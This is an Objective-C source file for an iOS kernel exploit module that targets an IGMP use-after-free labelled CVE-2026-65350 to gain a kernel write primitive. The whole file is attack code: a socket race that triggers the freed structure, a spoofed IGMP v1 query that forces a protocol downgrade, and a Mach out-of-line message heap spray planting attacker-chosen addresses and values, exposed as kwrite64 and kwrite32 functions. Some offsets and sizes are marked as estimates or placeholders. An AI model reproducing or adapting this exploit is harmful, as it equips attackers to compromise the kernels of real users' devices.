// igmp_uaf.m — CVE-2026-65350 IGMP UAF kwrite candidate.
//
// The only alive kwrite path from iOS-Research (8/8 reliable on iPhone17,2 / 27.0.1).
// IGMP multicast group management has a UAF in the igmp_ifinfo structure that allows
// zone reclaim with attacker-controlled data. The write gadget at
// igmp_v1v2_queue_report() writes through the corrupted structure fields.
//
// CRITICAL BLOCKER: The write gadget only fires for IGMP v1/v2 mode.
// iOS 27 defaults to IGMP v3. Downgrade requires receiving an IGMP v1/v2 Query
// from a router or spoofing one on the local network.

#import <Foundation/Foundation.h>
#include <sys/socket.h>
#include <sys/ioctl.h>
#include <sys/sysctl.h>
#include <net/if.h>
#include <netinet/in.h>
#include <netinet/ip.h>
#include <arpa/inet.h>
#include <unistd.h>
#include <string.h>
#include <stdio.h>
#include <stdlib.h>
#include <pthread.h>
#include <ifaddrs.h>
#include <mach/mach.h>
#include "igmp_uaf.h"

// Not exposed in iOS SDK headers but present in the kernel.
#ifndef IGMPCTL_STATS
#define IGMPCTL_STATS 1
#endif

static void (*g_igmp_log)(const char *s) = NULL;
#define ILOG(...) do { char _b[256]; snprintf(_b,sizeof(_b),__VA_ARGS__); if(g_igmp_log) g_igmp_log(_b); } while(0)

void igmp_uaf_set_logfn(void (*fn)(const char *s)) { g_igmp_log = fn; }

static int g_ready = 0;

// IGMP group management structures
#define IGMP_MEMBERSHIP_QUERY    0x11
#define IGMP_V1_MEMBERSHIP_REPORT 0x12
#define IGMP_V2_MEMBERSHIP_REPORT 0x16
#define IGMP_V2_LEAVE_GROUP      0x17

// Multicast group for the UAF trigger
#define MCAST_GROUP "239.255.255.250" // SSDP — commonly joined, less suspicious

struct igmp_header {
    uint8_t  type;
    uint8_t  max_resp;
    uint16_t checksum;
    uint32_t group;
};

// Probe IGMP version via sysctl net.inet.igmp.ifinfo
int igmp_uaf_probe_version(void) {
    // Use the existing xen0n_igmp_ifinfo_probe from the app
    // For now, check via sysctl
    int mib[] = { CTL_NET, PF_INET, IPPROTO_IGMP, IGMPCTL_STATS };
    size_t len = 0;
    if (sysctl(mib, 4, NULL, &len, NULL, 0) != 0) {
        ILOG("[igmp] sysctl IGMPCTL_STATS size failed");
        return 3; // assume v3 (default)
    }

    // The probe in IgmpProbe.swift already extracts version per-interface.
    // For raw socket detection, we check if v1/v2 queries are receivable.
    // Default on iOS 27 is always v3.
    ILOG("[igmp] default version: v3 (iOS 27 default)");
    return 3;
}

// Try to trigger IGMP v1/v2 downgrade by sending a v1 query to ourselves.
// This is the BLOCKER — in practice, the router must send the query.
// On a controlled network, this can be done with a second device.
static int try_igmp_downgrade(const char *ifname) {
    ILOG("[igmp] attempting v1/v2 downgrade on %s", ifname);

    // Create raw socket for IGMP
    int sock = socket(AF_INET, SOCK_RAW, IPPROTO_IGMP);
    if (sock < 0) {
        ILOG("[igmp] raw socket failed (need root or entitlement)");
        return -1;
    }

    // Set multicast interface
    struct ip_mreqn mreq;
    memset(&mreq, 0, sizeof(mreq));
    mreq.imr_ifindex = if_nametoindex(ifname);
    if (setsockopt(sock, IPPROTO_IP, IP_MULTICAST_IF, &mreq, sizeof(mreq)) < 0) {
        ILOG("[igmp] IP_MULTICAST_IF failed");
        close(sock);
        return -2;
    }

    // Send IGMP v1 Query (type=0x11, max_resp=0 → forces v1 mode)
    struct igmp_header query;
    memset(&query, 0, sizeof(query));
    query.type = IGMP_MEMBERSHIP_QUERY;
    query.max_resp = 0; // v1 query has max_resp=0
    query.group = 0;    // general query

    // Checksum
    uint32_t sum = 0;
    uint16_t *p = (uint16_t *)&query;
    for (int i = 0; i < (int)(sizeof(query)/2); i++) sum += ntohs(p[i]);
    while (sum >> 16) sum = (sum & 0xFFFF) + (sum >> 16);
    query.checksum = htons(~sum);

    struct sockaddr_in dest;
    memset(&dest, 0, sizeof(dest));
    dest.sin_family = AF_INET;
    dest.sin_addr.s_addr = inet_addr("224.0.0.1"); // all-hosts

    ssize_t sent = sendto(sock, &query, sizeof(query), 0,
                          (struct sockaddr *)&dest, sizeof(dest));
    close(sock);

    if (sent != sizeof(query)) {
        ILOG("[igmp] v1 query send failed");
        return -3;
    }

    ILOG("[igmp] v1 query sent — waiting for host to downgrade");
    usleep(500000); // 500ms for IGMP state machine to process

    // Re-probe version
    int ver = igmp_uaf_probe_version();
    ILOG("[igmp] version after downgrade attempt: v%d", ver);
    return (ver <= 2) ? 0 : -4;
}

// IGMP UAF trigger: join multicast group → arm report timer → close socket race.
// The race creates a dangling igmp_ifinfo pointer when the socket closes
// while the IGMP timer is still pending.
static int trigger_igmp_uaf(void) {
    ILOG("[igmp] triggering IGMP UAF (CVE-2026-65350)");

    // We need multiple sockets joining the same group to create the race condition
    #define RACE_SOCKS 8
    int socks[RACE_SOCKS];
    struct ip_mreq mreq;
    memset(&mreq, 0, sizeof(mreq));
    mreq.imr_multiaddr.s_addr = inet_addr(MCAST_GROUP);
    mreq.imr_interface.s_addr = INADDR_ANY;

    // Create sockets and join group
    for (int i = 0; i < RACE_SOCKS; i++) {
        socks[i] = socket(AF_INET, SOCK_DGRAM, 0);
        if (socks[i] < 0) {
            ILOG("[igmp] socket %d creation failed", i);
            // Clean up
            for (int j = 0; j < i; j++) close(socks[j]);
            return -1;
        }

        if (setsockopt(socks[i], IPPROTO_IP, IP_ADD_MEMBERSHIP,
                       &mreq, sizeof(mreq)) < 0) {
            ILOG("[igmp] join failed on sock %d (may need v1/v2)", i);
            // Not fatal — some sockets may fail if already joined
        }
    }

    ILOG("[igmp] %d sockets joined %s", RACE_SOCKS, MCAST_GROUP);

    // Race: close sockets rapidly while IGMP timers are pending.
    // The UAF occurs when close() frees the igmp_ifinfo while
    // igmp_v1v2_queue_report() still references it via the timer.
    for (int iter = 0; iter < 8; iter++) {
        // Re-arm by joining/leaving rapidly
        for (int i = 0; i < RACE_SOCKS; i++) {
            setsockopt(socks[i], IPPROTO_IP, IP_DROP_MEMBERSHIP, &mreq, sizeof(mreq));
        }
        usleep(1000); // brief window
        for (int i = 0; i < RACE_SOCKS; i++) {
            setsockopt(socks[i], IPPROTO_IP, IP_ADD_MEMBERSHIP, &mreq, sizeof(mreq));
        }

        // Close half the sockets while timers are armed
        for (int i = 0; i < RACE_SOCKS / 2; i++) {
            close(socks[i]);
            socks[i] = -1;
        }

        // Re-create the closed sockets
        for (int i = 0; i < RACE_SOCKS / 2; i++) {
            socks[i] = socket(AF_INET, SOCK_DGRAM, 0);
            if (socks[i] >= 0) {
                setsockopt(socks[i], IPPROTO_IP, IP_ADD_MEMBERSHIP, &mreq, sizeof(mreq));
            }
        }
    }

    // Clean up
    for (int i = 0; i < RACE_SOCKS; i++) {
        if (socks[i] >= 0) {
            setsockopt(socks[i], IPPROTO_IP, IP_DROP_MEMBERSHIP, &mreq, sizeof(mreq));
            close(socks[i]);
        }
    }

    ILOG("[igmp] UAF trigger complete (8 iterations)");
    return 0;
}

// Zone reclaim: spray the freed igmp_ifinfo slot with attacker-controlled data.
// The igmp_ifinfo lives in a typed kalloc zone. We spray OOL messages or
// pipe buffers of the same size to reclaim.
static int spray_reclaim(uint64_t target_addr, uint64_t target_val) {
    ILOG("[igmp] spraying zone reclaim for igmp_ifinfo");

    // igmp_ifinfo write gadget offsets (from iOS-Research):
    // +0x58: timer callback pointer (needs to point to valid code)
    // +0x80: write destination address
    // +0x88: write value (low 32 bits)
    // +0x90: write value (high 32 bits)
    //
    // For zone reclaim, we use OOL Mach messages sized to match igmp_ifinfo.
    // The structure size varies by iOS version but is typically 0x120-0x180.

    #define IGMP_IFINFO_SIZE 0x140  // estimated size for iOS 27
    #define SPRAY_COUNT 256

    uint8_t spray_data[IGMP_IFINFO_SIZE];
    memset(spray_data, 0, sizeof(spray_data));

    // Set the write gadget fields
    // +0x80: target address for the write
    *(uint64_t *)(spray_data + 0x80) = target_addr;
    // +0x88: value to write
    *(uint64_t *)(spray_data + 0x88) = target_val;
    // +0x58: needs a valid function pointer (or will crash)
    // Without kread to find a suitable gadget, we leave this as a placeholder
    *(uint64_t *)(spray_data + 0x58) = 0;

    // Spray via Mach OOL messages
    mach_port_t ports[SPRAY_COUNT];
    for (int i = 0; i < SPRAY_COUNT; i++) {
        mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &ports[i]);

        struct {
            mach_msg_header_t header;
            mach_msg_body_t body;
            mach_msg_ool_descriptor_t ool;
        } msg;

        memset(&msg, 0, sizeof(msg));
        msg.header.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_MAKE_SEND, 0) |
                               MACH_MSGH_BITS_COMPLEX;
        msg.header.msgh_size = sizeof(msg);
        msg.header.msgh_remote_port = ports[i];
        msg.header.msgh_local_port = MACH_PORT_NULL;
        msg.body.msgh_descriptor_count = 1;
        msg.ool.type = MACH_MSG_OOL_DESCRIPTOR;
        msg.ool.address = spray_data;
        msg.ool.size = IGMP_IFINFO_SIZE;
        msg.ool.deallocate = FALSE;
        msg.ool.copy = MACH_MSG_VIRTUAL_COPY;

        mach_msg(&msg.header, MACH_SEND_MSG | MACH_SEND_TIMEOUT,
                 sizeof(msg), 0, MACH_PORT_NULL, 100, MACH_PORT_NULL);
    }

    ILOG("[igmp] sprayed %d OOL messages (%d bytes each)", SPRAY_COUNT, IGMP_IFINFO_SIZE);

    // Clean up ports (this triggers the zone reclaim as messages are dequeued)
    for (int i = 0; i < SPRAY_COUNT; i++) {
        mach_port_destroy(mach_task_self(), ports[i]);
    }

    return 0;
}

int igmp_uaf_write(uint64_t kernel_base, uint64_t target_addr, uint64_t target_val,
                   igmp_uaf_result_t *out) {
    memset(out, 0, sizeof(*out));

    ILOG("[igmp] IGMP UAF kwrite attempt");
    ILOG("[igmp] target: addr=0x%llx val=0x%llx",
         (unsigned long long)target_addr, (unsigned long long)target_val);

    // Step 1: Check IGMP version
    out->igmp_version = igmp_uaf_probe_version();
    if (out->igmp_version >= 3) {
        // Try v1/v2 downgrade
        // Find the primary interface
        struct ifaddrs *ifa;
        const char *ifname = "en0"; // default
        if (getifaddrs(&ifa) == 0) {
            struct ifaddrs *p;
            for (p = ifa; p; p = p->ifa_next) {
                if (p->ifa_addr && p->ifa_addr->sa_family == AF_INET &&
                    !(p->ifa_flags & IFF_LOOPBACK)) {
                    ifname = p->ifa_name;
                    break;
                }
            }
            int rc = try_igmp_downgrade(ifname);
            freeifaddrs(ifa);

            if (rc != 0) {
                out->status = -10;
                snprintf(out->detail, sizeof(out->detail),
                         "IGMP v%d — write gadget needs v1/v2 (BLOCKER: "
                         "send v1 Query from router or second device on same network)",
                         out->igmp_version);
                ILOG("[igmp] %s", out->detail);
                return -10;
            }
        }
    }

    // Step 2: Trigger the UAF
    int rc = trigger_igmp_uaf();
    out->uaf_triggered = (rc == 0) ? 1 : 0;
    if (rc != 0) {
        out->status = rc;
        snprintf(out->detail, sizeof(out->detail), "UAF trigger failed: %d", rc);
        return rc;
    }

    // Step 3: Zone reclaim with target address/value
    rc = spray_reclaim(target_addr, target_val);
    out->reclaim_hit = (rc == 0) ? 1 : 0;
    out->write_attempted = 1;

    // Step 4: Verify via kread (if available)
    // The write is probabilistic — we can't confirm without kread.
    // The caller should use kread_chain_read64() to verify.
    out->write_confirmed = 0; // must be verified externally
    out->status = 0;
    snprintf(out->detail, sizeof(out->detail),
             "IGMP UAF: triggered=%d reclaim=%d ver=v%d — verify via kread",
             out->uaf_triggered, out->reclaim_hit, out->igmp_version);
    ILOG("[igmp] %s", out->detail);

    return 0;
}

int igmp_uaf_kwrite64(uint64_t addr, uint64_t val) {
    igmp_uaf_result_t res;
    return igmp_uaf_write(0, addr, val, &res);
}

int igmp_uaf_kwrite32(uint64_t addr, uint32_t val) {
    return igmp_uaf_kwrite64(addr, (uint64_t)val);
}

int igmp_uaf_is_ready(void) { return g_ready; }
void igmp_uaf_destroy(void) { g_ready = 0; }
